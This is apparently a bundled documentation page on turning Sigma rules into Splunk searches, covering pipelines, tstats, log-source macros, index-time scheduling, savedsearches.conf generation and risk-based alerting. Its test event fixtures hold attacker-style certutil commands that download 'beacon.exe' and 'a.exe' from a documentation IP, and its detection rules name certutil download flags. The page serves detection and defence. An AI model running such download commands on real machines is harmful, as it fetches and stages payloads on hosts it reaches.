var e=`---
icon: splunk
title: Splunk
description: Map your sourcetypes, pick the pipeline, search data models with tstats, schedule by index time, ship savedsearches.conf and tune with risk scores and Sigma filters.
badges: ["windows / security", "windows / process_creation", "savedsearches", "tstats", "RBA"]
---

A converted Splunk rule with no index, a field name in the wrong case or a window that skips late events still runs and returns zero rows, which looks like a working rule. The sections below follow one certutil rule from the forwarders to a risk-scored alert.

> [!TIP] Do this
> 1. Run \`| tstats count where index=* by index, source, sourcetype\` to see how Windows and Sysmon data arrive.
> 2. Convert process rules with \`-p splunk_cim -f data_model\` and keep Sysmon-only rules as raw searches.
> 3. Start every search with a per-category macro such as \`\` \`sigma_process_creation\` \`\` that holds the index and sourcetype.
> 4. Schedule with \`dispatch.index_earliest\` and a wide \`dispatch.earliest_time\`, after measuring lag.
> 5. Ship \`savedsearches.conf\` from a CI merge step that adds the schedule and throttles on \`dest,user\`.
> 6. Score behaviour rules into the risk index from their Sigma \`level\` and page on the risk incident rule.
> 7. Keep scanners and jump hosts in lookups and per-rule exceptions in [Sigma filters](/docs/filtering).

## Windows data in Splunk

The [Splunk Add-on for Microsoft Windows](https://splunkbase.splunk.com/app/742) extracts the event number as \`EventCode\`, while every Sigma rule says \`EventID\`, so a converted rule finds nothing on add-on data until a pipeline or a field alias bridges the two. The \`source\` also changes with each input's \`renderXml\` setting, and most estates have both.

| Input | \`source\` | Notes |
|---|---|---|
| Classic (\`renderXml = false\`) | \`WinEventLog:Security\` | What the \`splunk_windows\` pipeline expects. |
| XML (\`renderXml = true\`) | \`XmlWinEventLog:Security\` | Pipelines that hard-code \`WinEventLog:\` miss it. |
| Sysmon | \`XmlWinEventLog:Microsoft-Windows-Sysmon/Operational\` | Rendered as XML. Field names match Sigma's. |

Only \`splunk_windows\` rewrites \`EventID\` and adds a source. Put your own \`source\` names into a pipeline, the same way ESCU's [\`wineventlog_security\` macro](https://github.com/splunk/security_content/blob/develop/macros/wineventlog_security.yml) matches both the classic and the XML name.

\`\`\`sigma live targets="splunk@splunk_windows,splunk@windows-audit,splunk"
title: Failed network logons
logsource:
  product: windows
  service: security
detection:
  selection:
    EventID: 4625
    LogonType: 3
  condition: selection
\`\`\`

Two search-time habits explain most other empty results. Field names are case-sensitive and values aren't, so \`CommandLine="*urlcache*"\` matches \`URLCACHE\` while \`commandline=...\` matches nothing. Leading wildcards such as \`Image="*\\\\certutil.exe"\`, which Sigma's \`endswith\` produces, can't use the index lexicon, so Splunk reads every event in the window. [Data models](#data-models-and-tstats) avoid that scan.

> [!WARNING] NLA turns RDP failures into type 3
> With Network Level Authentication, credentials are checked before the RDP session exists. Sophos X-Ops [notes](https://www.sophos.com/en-us/blog/remote-desktop-protocol-queries-for-investigation) that a failed RDP logon then appears as 4625 with \`LogonType: 3\` rather than 10. A rule that counts only type 10 failures misses RDP brute force on most modern servers. [Password spraying](/docs/deeper/spraying) covers the counting.

## Pick the pipeline

Each way of collecting process starts needs its own pipeline. Compare four in the target menu.

\`\`\`sigma live targets="splunk,splunk@sysmon,splunk@windows-audit,splunk@splunk_cim"
title: Certutil download
logsource:
  product: windows
  category: process_creation
detection:
  img:
    - Image|endswith: '\\certutil.exe'
    - OriginalFileName: CertUtil.exe
  cli:
    CommandLine|contains|windash: '-urlcache'
  condition: img and cli
\`\`\`

| Pipeline | Adds | Use when |
|---|---|---|
| none | nothing | You alias fields yourself in \`props.conf\`. |
| \`sysmon\` | \`EventID=1\` | Sysmon via the [Splunk Add-on for Sysmon](https://splunkbase.splunk.com/app/5709). |
| \`windows-audit\` | \`EventID=4688\`, \`Image\` becomes \`NewProcessName\` | Security 4688 only. No \`OriginalFileName\` exists there, so that branch can't match. |
| \`splunk_cim\` | \`Processes.*\` data model fields | You search accelerated [CIM](https://docs.splunk.com/Documentation/CIM/latest/User/Endpoint) (Common Information Model) data with \`tstats\`. |

Use \`sysmon\` for raw searches and \`splunk_cim\` for anything that runs often, as the data model also covers every EDR (endpoint detection and response) product that feeds it. The [pipelines page](/docs/data-quality/field-mapping) explains how to stack your own pipeline on top of these.

## Data models and tstats

CIM add-ons map Sysmon's \`Image\` and your EDR's path field onto \`Processes.process_path\`, and \`tstats\` searches the [accelerated](https://docs.splunk.com/Documentation/Splunk/latest/Knowledge/Acceleratedatamodels) summaries instead of raw events. The live editor shows the default format, so this is \`sigma convert -t splunk -p splunk_cim -f data_model\` for a certutil rule, with line breaks added.

\`\`\`spl [sigma-cli output, data_model format]
| tstats summariesonly=false allow_old_summaries=true fillnull_value="null"
    count min(_time) as firstTime max(_time) as lastTime
    from datamodel=Endpoint.Processes
    where Processes.process_path="*\\\\certutil.exe" Processes.process="*urlcache*"
    by Processes.process Processes.dest Processes.process_current_directory
       Processes.process_path Processes.process_integrity_level
       Processes.original_file_name Processes.parent_process
       Processes.parent_process_path Processes.parent_process_guid
       Processes.parent_process_id Processes.process_guid Processes.process_id
       Processes.user
| \`drop_dm_object_name(Processes)\`
| convert timeformat="%Y-%m-%dT%H:%M:%S" ctime(firstTime)
| convert timeformat="%Y-%m-%dT%H:%M:%S" ctime(lastTime)
\`\`\`

The \`by\` clause gives one row per distinct command line. \`summariesonly=false\` reads raw events for any range acceleration hasn't summarised yet, which is slower but complete. Pass \`-O summariesonly=true\` only when your scheduled window ends a few minutes in the past. Splunk's own content sets this through a [\`summariesonly_config\` macro](https://github.com/splunk/security_content/blob/develop/macros/summariesonly_config.yml), added in June 2024, and ships it as \`false\`.

## Fields outside the data model

\`Endpoint.Processes\` has no field for a file's description, its company name or its hashes as Sysmon writes them, and \`splunk_cim\` refuses any Sigma field it can't map. The rule below finds a renamed certutil by its PE original file name or description. Switch between \`splunk\` and \`splunk@splunk_cim\`.

\`\`\`sigma live targets="splunk,splunk@splunk_cim" focus="8-10"
title: Renamed certutil downloads a file
id: 0b7c2e5a-4f1d-4b8e-9c3a-6d2e1f0a9b84
logsource:
  product: windows
  category: process_creation
detection:
  selection_pe:
    - OriginalFileName: 'CertUtil.exe'
    - Description: 'CertUtil.exe'
  selection_cli:
    CommandLine|contains: 'urlcache'
  filter_main_name:
    Image|endswith: '\\certutil.exe'
  condition: all of selection_* and not filter_main_name
level: high
\`\`\`
\`\`\`json events
[
  {"_expect": true, "_note": "An attacker downloads a payload with a renamed copy of certutil", "Image": "C:\\\\Users\\\\Public\\\\cu.exe", "OriginalFileName": "CertUtil.exe", "Description": "CertUtil.exe", "CommandLine": "cu.exe -urlcache -f http://203.0.113.7/a.exe a.exe"},
  {"_expect": false, "_note": "The real certutil in System32 downloads a file under its own name", "Image": "C:\\\\Windows\\\\System32\\\\certutil.exe", "OriginalFileName": "CertUtil.exe", "Description": "CertUtil.exe", "CommandLine": "certutil.exe -urlcache -f http://203.0.113.7/a.exe a.exe"},
  {"_expect": false, "_note": "A renamed copy of certutil hashes a file without downloading anything", "Image": "C:\\\\Users\\\\Public\\\\cu.exe", "OriginalFileName": "CertUtil.exe", "Description": "CertUtil.exe", "CommandLine": "cu.exe -hashfile a.exe SHA256"}
]
\`\`\`

The CIM target stops with an error that lists the fields it supports, and \`Description\` isn't one. Delete that line and it converts, as \`OriginalFileName\` maps to \`Processes.original_file_name\`. That error forces a decision per rule. Keep rules on Sysmon-only fields as raw searches, and move the rest to \`tstats\`.

> [!WARNING] Regular expressions run after tstats
> The backend moves a \`|re\` modifier to a \`| regex\` command after \`tstats\`. A rule whose only strong condition is a regular expression gets no speed from the data model.

## Hunting in Splunk

Convert SigmaHQ's [\`rules-threat-hunting/\`](https://github.com/SigmaHQ/sigma/tree/master/rules-threat-hunting) and run them over 30 days as a list of leads. Add the stacking yourself. This hand-written query counts the hosts that ran each parent and child pair.

\`\`\`spl [hand-written hunt]
| tstats summariesonly=true count dc(Processes.dest) as hosts
    from datamodel=Endpoint.Processes
    where Processes.process_name IN ("certutil.exe", "mshta.exe", "rundll32.exe")
    by Processes.parent_process_name Processes.process_name
| where hosts < 3
| sort hosts
\`\`\`

Start at the pairs seen on one or two hosts. When the hunt finds something real, write the narrow version back into Sigma so it runs on every backend.

## One macro per log source

None of these conversions names an index, so Splunk searches the owning role's default indexes. Hard-coding \`index=\` breaks every rule the day the EDR team moves its data. This pipeline starts each search with a macro named after the rule's log source, as ESCU does.

\`\`\`sigma live targets="splunk@sysmon,splunk"
title: Certutil download
logsource:
  product: windows
  category: process_creation
detection:
  img:
    - Image|endswith: '\\certutil.exe'
    - OriginalFileName: CertUtil.exe
  cli:
    CommandLine|contains|windash: '-urlcache'
  condition: img and cli
\`\`\`
\`\`\`yaml pipeline focus="9"
name: Sigma log source macros
priority: 100
allowed_backends:
  - splunk
postprocessing:
  - id: logsource_macro
    type: template
    template: |-
      \`sigma_{{ rule.logsource.category or rule.logsource.service }}\` {{ query }}
\`\`\`

The app's \`macros.conf\` holds one stanza per Sigma category or service, which the data owners review.

\`\`\`ini [Hand-written: macros.conf]
[sigma_process_creation]
definition = index=edr source="XmlWinEventLog:Microsoft-Windows-Sysmon/Operational"

[sigma_security]
definition = index=wineventlog (source="WinEventLog:Security" OR source="XmlWinEventLog:Security")
\`\`\`

A rule whose category has no macro fails with an unknown macro error on its first run. The rule itself only knows \`-urlcache\`. The [LOLBAS entry for certutil](https://lolbas-project.github.io/lolbas/Binaries/Certutil/) also lists \`-verifyctl\` and \`-URL\`, and SigmaHQ's [certutil download rule](https://github.com/SigmaHQ/sigma/blob/master/rules/windows/process_creation/proc_creation_win_certutil_download.yml) matches all three, so copy that flag list before you ship it.

## Search by index time

Every event has \`_time\`, when it happened, and \`_indextime\`, when Splunk indexed it. A scheduled search over \`_time\` misses an event that arrives after its window was searched, as [Late events](/docs/time#late-events) shows. The \`_index_earliest\` and \`_index_latest\` modifiers pick the window by arrival, so each run sees every event that arrived since the previous run, however old its timestamp. The pipeline below adds them to every converted search, with an \`index_lag_seconds\` field that tells you how late the event was.

\`\`\`sigma live targets="splunk"
title: Certutil download
logsource:
  product: windows
  category: process_creation
detection:
  img:
    - Image|endswith: '\\certutil.exe'
    - OriginalFileName: CertUtil.exe
  cli:
    CommandLine|contains|windash: '-urlcache'
  condition: img and cli
\`\`\`
\`\`\`yaml pipeline focus="6-8,13"
name: Splunk index-time window
priority: 100
allowed_backends:
  - splunk
vars:
  earliest: -24h
  index_earliest: -15m@m
  index_latest: '@m'
postprocessing:
  - id: splunk_index_time
    type: simple_template
    template: |-
      earliest={pipeline.vars[earliest]} _index_earliest={pipeline.vars[index_earliest]} _index_latest={pipeline.vars[index_latest]} {query}
      | eval index_lag_seconds=_indextime-_time
      | sort 0 - _indextime
\`\`\`

| Setting | Value | Reason |
|---|---|---|
| \`_index_earliest\` | \`-15m@m\` | It matches the schedule, so every arrival is searched once. |
| \`_index_latest\` | \`@m\` | It snaps to the minute, so runs neither overlap nor leave a gap. |
| \`earliest\` | \`-24h\` | Splunk still prunes buckets by \`_time\`, so this sets how late an event can be and still be found. Keep it wide. |

ESCU's [default schedule](https://github.com/splunk/contentctl/blob/main/contentctl/templates/deployments/escu_default_configuration_ttp.yml) for TTP (tactics, techniques and procedures) rules runs hourly over \`-70m@m\` to \`-10m@m\` instead, which absorbs ten minutes of lag and no more. The index-time window has no such ceiling, so prefer it. Neither approach helps an event stamped in the future, so fix timestamp parsing for any source that shows negative lag.

## Measure lag

Set \`earliest\` from your worst forwarder's lag. \`tstats\` reads \`_indextime\` from the index files, so this covers a day of every index in seconds.

\`\`\`spl [Lag by sourcetype]
| tstats max(_indextime) as indextime where index=* earliest=-24h
    by index, sourcetype, _time span=1s
| eval lag=indextime-_time
| stats perc95(lag) as p95 max(lag) as worst by index, sourcetype
| sort - p95
\`\`\`

The \`span\` goes on \`_time\`, as \`tstats\` can't bin \`_indextime\`. If a source's \`p95\` exceeds your schedule interval, searches by \`_time\` already miss its events. Run it as a daily report. A \`worst\` that jumps from minutes to hours usually means a forwarder stopped and caught up.

## Ship as savedsearches.conf

Ship searches in an app, not through the UI. The backend's \`savedsearches\` format writes one stanza per rule, named after its title, with a counter appended when two titles collide. Here is \`sigma convert -t splunk -f savedsearches --without-pipeline\` for a short certutil rule.

\`\`\`ini [sigma-cli output, savedsearches format]
[default]
dispatch.earliest_time = -30d
dispatch.latest_time = now

[Certutil download]
description = Certutil fetching a file from a URL.
search = Image="*\\\\certutil.exe" CommandLine="*urlcache*"
\`\`\`

The 30-day \`[default]\` window only suits a backfill. \`-O min_time=-20m -O max_time=-5m\` changes it, but the command line can't set a cron schedule, throttling or a risk action. A postprocessing template in this format receives the whole stanza, so the macro and index-time templates above write their text on a line above it.

## Merge settings in CI

Build the file in a short Python step instead. It converts each rule with the default format, where the macro pipeline (saved as \`macro.yml\`) works, and merges in settings from a \`splunk.yml\` next to the rules. Defaults apply to every rule, and a rule's ID overrides any of them. The index-time window moves into \`dispatch.index_earliest\` and \`dispatch.index_latest\`, which [\`savedsearches.conf\`](https://github.com/splunk/vscode-extension-splunk/blob/master/spec_files/8.2/savedsearches.conf.spec) accepts for this purpose.

\`\`\`yaml [splunk.yml]
default:
  cron_schedule: '*/15 * * * *'
  dispatch.earliest_time: -24h
  dispatch.latest_time: now
  dispatch.index_earliest: -15m@m
  dispatch.index_latest: '@m'
  alert.digest_mode: 0
  alert.suppress: 1
  alert.suppress.period: 1h
  alert.suppress.fields: dest,user
0b7c9d4e-2f1a-4c3b-8e5d-6a7f8b9c0d1e:  # Certutil download
  alert.suppress.period: 4h
\`\`\`

\`\`\`python [merge.py]
"""Convert rules/ for Splunk and merge each rule with its settings from splunk.yml.

    python3 merge.py rules/*.yml > savedsearches.conf
"""
import sys
import yaml
from sigma.backends.splunk import SplunkBackend
from sigma.collection import SigmaCollection
from sigma.pipelines.sysmon import sysmon_pipeline
from sigma.processing.pipeline import ProcessingPipeline

macros = ProcessingPipeline.from_yaml(open("macro.yml").read())
backend = SplunkBackend(sysmon_pipeline() + macros)
settings = yaml.safe_load(open("splunk.yml"))

for rule in SigmaCollection.load_ruleset(sys.argv[1:]).rules:
    conf = {
        "description": rule.description,
        "search": backend.convert_rule(rule)[0],
        "enableSched": 1,
        "counttype": "number of events",
        "relation": "greater than",
        "quantity": 0,
        **settings["default"],
        **settings.get(str(rule.id), {}),
    }
    print(f"[{rule.title}]")
    for key, value in conf.items():
        print(f"{key} = {value}")
    print()
\`\`\`

Here is the stanza \`python3 merge.py rules/*.yml\` writes for the certutil rule, with its four-hour throttle from the override.

\`\`\`ini [merge.py output]
[Certutil download]
description = Certutil fetching a file from a URL.
search = \`sigma_process_creation\` EventID=1 (Image="*\\\\certutil.exe" OR OriginalFileName="CertUtil.exe") (CommandLine="*-urlcache*" OR CommandLine="*/urlcache*" OR CommandLine="*–urlcache*" OR CommandLine="*—urlcache*" OR CommandLine="*―urlcache*")
enableSched = 1
counttype = number of events
relation = greater than
quantity = 0
cron_schedule = */15 * * * *
dispatch.earliest_time = -24h
dispatch.latest_time = now
dispatch.index_earliest = -15m@m
dispatch.index_latest = @m
alert.digest_mode = 0
alert.suppress = 1
alert.suppress.period = 4h
alert.suppress.fields = dest,user
\`\`\`

Run the script in the same job as the [CI](/docs/detection-as-code/deployment) conversion check, so a rule that stops converting fails the job and doesn't reach the app. Splunk merges stanzas that share a name, so fail the job when two rules share a title too.

> [!TIP] Spread the quarter-hour pile-up
> Rules on \`*/15 * * * *\` all start at :00, :15, :30 and :45, and the scheduler skips whatever it can't fit. Don't stagger them by hand with crons such as \`3-59/15\`, as the [spec](https://github.com/splunk/vscode-extension-splunk/blob/master/spec_files/8.2/savedsearches.conf.spec) says \`allow_skew\` can then only move the second a search starts. Add \`allow_skew: 5m\` to the \`default\` block instead. Each search's skew stays constant between runs, so its 15-minute index-time windows still line up end to end. Splunk's [schedule windows vs. skewing](https://www.splunk.com/en_us/blog/platform/schedule-windows-vs-skewing.html) post prefers \`schedule_window\` for searches that can start late.

## Throttle per host

The \`alert.suppress\` defaults in \`splunk.yml\` make Splunk raise one alert per \`dest\` and \`user\` pair, then stay silent about that pair for an hour. Per-result throttling needs \`alert.digest_mode = 0\`, as digest mode treats each run as one alert. An empty \`alert.suppress.fields\` throttles the whole search, so the first host to match silences every other compromised host during an outbreak. With [risk-based alerting](#risk-based-alerting), throttle the risk incident rule and leave the rules that feed it alone.

## Risk-based alerting

In [risk-based alerting](https://github.com/splunk/rba) (RBA), behaviour rules write scored risk events against a host or user, and a risk incident rule fires when one object collects enough risk or enough distinct rules in a window. Enterprise Security 8 calls risk events [intermediate findings](https://help.splunk.com/en/splunk-enterprise-security-8/administer/8.0/findings) and notables findings. [Weak signals](/docs/correlation#chaining-weak-signals) covers the method.

Map Sigma's \`level\` to a score. Splunk's [contentctl](https://github.com/splunk/contentctl) derives severity from a score with these bands, so read them in reverse.

| Sigma \`level\` | Risk score | Treatment |
|---|---|---|
| \`informational\` | 0 to 20 | Risk only, often skipped |
| \`low\` | 21 to 40 | Risk only |
| \`medium\` | 41 to 60 | Risk only, the bulk of behaviour rules |
| \`high\` | 61 to 80 | Risk, and a finding if it fires alone |
| \`critical\` | 81 to 100 | Finding immediately |

Add the risk action as per-rule keys in \`splunk.yml\`. This stanza is hand-written in the shape contentctl generates for ESCU detections.

\`\`\`ini [savedsearches.conf (hand-written)]
[Certutil download]
action.risk = 1
action.risk.param._risk_message = certutil downloaded a file on $dest$ as $user$
action.risk.param._risk = [{"risk_object_field": "dest", "risk_object_type": "system", "risk_score": 50}, {"risk_object_field": "user", "risk_object_type": "user", "risk_score": 50}, {"threat_object_field": "process", "threat_object_type": "process"}]
\`\`\`

> [!FIELD] Splunk Threat Research, 2023
> ESCU's risk incident rule [Windows Common Abused Cmd Shell Risk Behavior](https://github.com/splunk/security_content/blob/develop/detections/endpoint/windows_common_abused_cmd_shell_risk_behavior.yml) fires when four or more distinct rules hit one host. Its notes call four or five "decent in a lab" and say it may need raising in production, so measure yours against a month of your own risk index.

One rule firing a hundred times can still cross the threshold alone. Adopt the RBA community's [score stacking limit](https://github.com/splunk/rba/blob/main/docs/searches/limit_score_stacking.md), or count distinct rules instead of summing scores.

> [!TIP] Stop the sliding-window repeats
> A rolling window fires the same host again as risk events arrive and age out. The RBA community's [deduplication method](https://github.com/splunk/rba/blob/main/docs/searches/deduplicate_notables.md) records \`alert=yes\` or \`alert=no\` per entity in a lookup and lets a finding through only when something about that entity changed.

> [!TIP] Score threat objects by rarity
> A command line seen on one laptop deserves more points than one seen on 400 servers. The [threat object prevalence](https://github.com/splunk/rba/blob/main/docs/searches/threat_object_prevalence.md) search runs \`| from datamodel Risk.All_Risk\` over at least 7 days and counts users, hosts and rules per threat object, so the incident rule can weight rare objects up.

## Lookups or Sigma filters

| Exclusion | Home | Owner |
|---|---|---|
| Vulnerability scanners, jump hosts, VIP users | Lookup, read by the rule's \`_filter\` macro | Asset team, outside Git |
| "The deployment agent runs certutil against our package server" | [Sigma filter](/docs/filtering) next to the rule | Detection team, reviewed in the pull request |

A lookup edited in the Splunk UI has no review and no history, so keep one-rule [false positives](/docs/first-detection#prove-it-with-events) out of it. The rule below has a filter for the deployment agent that fetches from \`pkg.contoso.com\`. Look at the filter tab and the events.

\`\`\`sigma live tutorial targets="splunk,splunk@splunk_cim" focus="7-13"
title: Certutil download
id: 5d8e2f1a-3c4b-4a6d-9e7f-1b2c3d4e5f60
logsource:
  product: windows
  category: process_creation
detection:
  selection_img:
    - Image|endswith: '\\certutil.exe'
    - OriginalFileName: 'CertUtil.exe'
  selection_cli:
    CommandLine|contains|windash:
      - '-urlcache'
      - '-verifyctl'
  condition: all of selection_*
level: medium
\`\`\`
\`\`\`json events
[
  {"_expect": true, "_note": "An attacker in a cmd shell downloads a payload with certutil", "Image": "C:\\\\Windows\\\\System32\\\\certutil.exe", "OriginalFileName": "CertUtil.exe", "ParentImage": "C:\\\\Windows\\\\System32\\\\cmd.exe", "CommandLine": "certutil.exe -urlcache -f http://203.0.113.7/beacon.exe C:\\\\Users\\\\Public\\\\b.exe"},
  {"_expect": true, "_note": "An attacker hides the trusted package host in the download path", "Image": "C:\\\\Windows\\\\System32\\\\certutil.exe", "OriginalFileName": "CertUtil.exe", "ParentImage": "C:\\\\Windows\\\\System32\\\\cmd.exe", "CommandLine": "certutil.exe -urlcache -f http://203.0.113.7/pkg.contoso.com/beacon.exe C:\\\\Users\\\\Public\\\\b.exe"},
  {"_expect": false, "_note": "The SCCM agent downloads an installer from the internal package server", "Image": "C:\\\\Windows\\\\System32\\\\certutil.exe", "OriginalFileName": "CertUtil.exe", "ParentImage": "C:\\\\Windows\\\\CCM\\\\CcmExec.exe", "CommandLine": "certutil.exe -urlcache -f https://pkg.contoso.com/agent/7.2.msi C:\\\\Windows\\\\ccmcache\\\\a.msi"},
  {"_expect": false, "_note": "A user in a cmd shell hashes an installer with certutil", "Image": "C:\\\\Windows\\\\System32\\\\certutil.exe", "OriginalFileName": "CertUtil.exe", "ParentImage": "C:\\\\Windows\\\\System32\\\\cmd.exe", "CommandLine": "certutil.exe -hashfile C:\\\\Temp\\\\a.msi SHA256"}
]
\`\`\`
\`\`\`yaml filter focus="9-10"
title: Deployment agent fetches packages
logsource:
  product: windows
  category: process_creation
filter:
  rules:
    - 5d8e2f1a-3c4b-4a6d-9e7f-1b2c3d4e5f60 # Certutil download
  selection:
    CommandLine|contains: 'pkg.contoso.com'
  condition: not selection
\`\`\`

The deployment agent stops alerting, and so does the second attack, because the attacker put \`pkg.contoso.com\` in the path of their own URL.

Before reading on, try to fix the filter so that the deployment agent stays quiet and both attacks fire. Look for a field in the agent's event that the attacker's command line can't change, and anchor the URL so it must start with the package server.

## The fixed filter

Tie the exclusion to two facts. The parent must be the deployment agent, and the URL must start with the package server's scheme and host.

\`\`\`sigma live targets="splunk,splunk@splunk_cim" focus="7-13"
title: Certutil download
id: 5d8e2f1a-3c4b-4a6d-9e7f-1b2c3d4e5f60
logsource:
  product: windows
  category: process_creation
detection:
  selection_img:
    - Image|endswith: '\\certutil.exe'
    - OriginalFileName: 'CertUtil.exe'
  selection_cli:
    CommandLine|contains|windash:
      - '-urlcache'
      - '-verifyctl'
  condition: all of selection_*
level: medium
\`\`\`
\`\`\`json events
[
  {"_expect": true, "_note": "An attacker in a cmd shell downloads a payload with certutil", "Image": "C:\\\\Windows\\\\System32\\\\certutil.exe", "OriginalFileName": "CertUtil.exe", "ParentImage": "C:\\\\Windows\\\\System32\\\\cmd.exe", "CommandLine": "certutil.exe -urlcache -f http://203.0.113.7/beacon.exe C:\\\\Users\\\\Public\\\\b.exe"},
  {"_expect": true, "_note": "An attacker hides the trusted package host in the download path", "Image": "C:\\\\Windows\\\\System32\\\\certutil.exe", "OriginalFileName": "CertUtil.exe", "ParentImage": "C:\\\\Windows\\\\System32\\\\cmd.exe", "CommandLine": "certutil.exe -urlcache -f http://203.0.113.7/pkg.contoso.com/beacon.exe C:\\\\Users\\\\Public\\\\b.exe"},
  {"_expect": false, "_note": "The SCCM agent downloads an installer from the internal package server", "Image": "C:\\\\Windows\\\\System32\\\\certutil.exe", "OriginalFileName": "CertUtil.exe", "ParentImage": "C:\\\\Windows\\\\CCM\\\\CcmExec.exe", "CommandLine": "certutil.exe -urlcache -f https://pkg.contoso.com/agent/7.2.msi C:\\\\Windows\\\\ccmcache\\\\a.msi"},
  {"_expect": false, "_note": "A user in a cmd shell hashes an installer with certutil", "Image": "C:\\\\Windows\\\\System32\\\\certutil.exe", "OriginalFileName": "CertUtil.exe", "ParentImage": "C:\\\\Windows\\\\System32\\\\cmd.exe", "CommandLine": "certutil.exe -hashfile C:\\\\Temp\\\\a.msi SHA256"}
]
\`\`\`
\`\`\`yaml filter focus="9-11"
title: Deployment agent fetches packages
logsource:
  product: windows
  category: process_creation
filter:
  rules:
    - 5d8e2f1a-3c4b-4a6d-9e7f-1b2c3d4e5f60 # Certutil download
  selection:
    ParentImage|endswith: '\\CCM\\CcmExec.exe'
    CommandLine|contains: ' https://pkg.contoso.com/'
  condition: not selection
\`\`\`

All four events now behave as expected. The leading space in \`' https://pkg.contoso.com/'\` requires the URL to begin as its own argument, so \`http://203.0.113.7/pkg.contoso.com/\` doesn't satisfy it. On \`splunk@splunk_cim\` the same filter becomes \`Processes.parent_process_path\` and \`Processes.process\` terms inside the data model search.

## Learning from ESCU

Splunk's [security_content](https://github.com/splunk/security_content) repository, shipped as ESCU (Enterprise Security Content Update), is the best reference for a finished Splunk detection. Most of its detections share one shape.

\`\`\`spl [ESCU pattern]
| tstats \`security_content_summariesonly\` count min(_time) as firstTime
    from datamodel=Endpoint.Processes
    where Processes.process_name="certutil.exe" Processes.process="*urlcache*"
    by Processes.dest Processes.user Processes.process
| \`drop_dm_object_name(Processes)\`
| \`certutil_download_filter\`
\`\`\`

Copy four habits. A \`type\` says what the detection does (\`TTP\` creates findings, \`Anomaly\` only adds risk, \`Hunting\` runs by hand, \`Correlation\` reads the risk index). The search ends in a \`_filter\` macro, shipped as \`search *\`, so local allow-lists survive content updates. Every detection lists \`drilldown_searches\` and has \`tests\` that replay [splunk/attack_data](https://github.com/splunk/attack_data). Compare each converted Sigma rule with the ESCU detection for the same technique, such as [Windows File Download Via CertUtil](https://github.com/splunk/security_content/blob/develop/detections/endpoint/windows_file_download_via_certutil.yml), and borrow its risk objects and drilldowns.

## References

- [pySigma Splunk backend](https://github.com/SigmaHQ/pySigma-backend-splunk)
- [Splunk Add-on for Microsoft Windows](https://splunkbase.splunk.com/app/742)
- [Splunk Add-on for Sysmon](https://splunkbase.splunk.com/app/5709)
- [Splunk CIM overview](https://docs.splunk.com/Documentation/CIM/latest/User/Overview)
- [Splunk CIM: Endpoint data model](https://docs.splunk.com/Documentation/CIM/latest/User/Endpoint)
- [Splunk: Accelerate data models](https://docs.splunk.com/Documentation/Splunk/latest/Knowledge/Acceleratedatamodels)
- [Splunk: tstats](https://docs.splunk.com/Documentation/Splunk/latest/SearchReference/Tstats)
- [Splunk: Write better searches](https://docs.splunk.com/Documentation/Splunk/latest/Search/Writebettersearches)
- [Splunk: Time modifiers (_index_earliest)](https://docs.splunk.com/Documentation/Splunk/latest/SearchReference/SearchTimeModifiers)
- [Splunk: savedsearches.conf spec (8.2)](https://github.com/splunk/vscode-extension-splunk/blob/master/spec_files/8.2/savedsearches.conf.spec)
- [Splunk: Throttle alerts](https://docs.splunk.com/Documentation/Splunk/latest/Alert/ThrottleAlerts)
- [Splunk: Schedule windows vs. skewing](https://www.splunk.com/en_us/blog/platform/schedule-windows-vs-skewing.html)
- [Splunk: Are you skipping? Please read](https://www.splunk.com/en_us/blog/tips-and-tricks/are-you-skipping-please-read.html?locale=en_us)
- [Splunk ES 8: Findings and intermediate findings](https://help.splunk.com/en/splunk-enterprise-security-8/administer/8.0/findings)
- [Splunk RBA community repository](https://github.com/splunk/rba)
- [Splunk RBA community: Limit score stacking](https://github.com/splunk/rba/blob/main/docs/searches/limit_score_stacking.md)
- [Splunk RBA community: Deduplicate notable events](https://github.com/splunk/rba/blob/main/docs/searches/deduplicate_notables.md)
- [Splunk RBA community: Threat object prevalence](https://github.com/splunk/rba/blob/main/docs/searches/threat_object_prevalence.md)
- [Splunk contentctl](https://github.com/splunk/contentctl)
- [Splunk contentctl: ESCU default TTP schedule](https://github.com/splunk/contentctl/blob/main/contentctl/templates/deployments/escu_default_configuration_ttp.yml)
- [Splunk security_content (ESCU)](https://github.com/splunk/security_content)
- [ESCU: wineventlog_security macro](https://github.com/splunk/security_content/blob/develop/macros/wineventlog_security.yml)
- [ESCU: summariesonly_config macro](https://github.com/splunk/security_content/blob/develop/macros/summariesonly_config.yml)
- [ESCU: Windows File Download Via CertUtil](https://github.com/splunk/security_content/blob/develop/detections/endpoint/windows_file_download_via_certutil.yml)
- [ESCU: Windows Common Abused Cmd Shell Risk Behavior](https://github.com/splunk/security_content/blob/develop/detections/endpoint/windows_common_abused_cmd_shell_risk_behavior.yml)
- [splunk/attack_data](https://github.com/splunk/attack_data)
- [SigmaHQ threat hunting rules](https://github.com/SigmaHQ/sigma/tree/master/rules-threat-hunting)
- [SigmaHQ: Suspicious Download Via Certutil.EXE](https://github.com/SigmaHQ/sigma/blob/master/rules/windows/process_creation/proc_creation_win_certutil_download.yml)
- [LOLBAS: Certutil](https://lolbas-project.github.io/lolbas/Binaries/Certutil/)
- [Sophos X-Ops: RDP queries for investigation](https://www.sophos.com/en-us/blog/remote-desktop-protocol-queries-for-investigation)
- [Event 4625: An account failed to log on](https://learn.microsoft.com/en-us/windows/security/threat-protection/auditing/event-4625)
- [ASD's ACSC: Best practices for event logging and threat detection](https://www.cyber.gov.au/business-government/detecting-responding-to-threats/event-logging/best-practices-for-event-logging-and-threat-detection)
`;export{e as default};
//# sourceMappingURL=splunk-CzCknJ1M.js.map